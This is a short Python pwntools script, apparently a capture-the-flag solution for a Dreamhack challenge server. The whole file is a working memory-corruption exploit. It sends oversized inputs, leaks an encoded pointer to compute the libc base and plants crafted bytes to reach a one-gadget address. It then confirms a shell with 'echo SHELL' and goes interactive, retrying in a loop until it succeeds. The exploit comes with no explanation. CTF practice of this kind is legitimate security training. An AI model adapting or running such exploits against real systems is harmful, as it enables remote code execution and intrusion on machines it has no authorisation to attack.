from pwn import *

HOST, PORT = '0.0.0.0', 31337
HOST, PORT = 'host3.dreamhack.games', 10128

while 1:
    try:
        r=remote(HOST,PORT)
        r.sendlineafter(b'> ', b'A'*0x110)

        r.sendlineafter(b'> ', b'B'*0x120)
        enc = u64(r.recvline().strip()[-8:])
        libc = (enc^0x4242424242424242)-0x2a1ca

        r.sendlineafter(b'> ', b'B'*0x120)
        r.sendlineafter(b'> ', b'A'*0x110)
        sh=libc+0xef52b
        r.sendlineafter(b'> ', b'B'*0x118+p64(0x42424242424e4242))
        r.sendlineafter(b'> ', b'B'*0x120)

        r.sendlineafter(b'> ', b'B'*0x118)
        r.sendlineafter(b'> ', b'B'*0x118)

        r.sendlineafter(b'> ', b'B'*0x118+p64(0x4242424242423169))
        r.sendlineafter(b'> ', b'B'*0x119+b'\x65'+b'B'*6)

        r.sendlineafter(b'> ', b'\x01')

        r.recvuntil(b'Invalid character detected!\n')
        r.sendline(b'echo SHELL')
        res=r.recvline()
        if b'SHELL' in res:
            r.interactive()            
            break
    except (EOFError, KeyboardInterrupt):
        continue
    finally:
        r.close()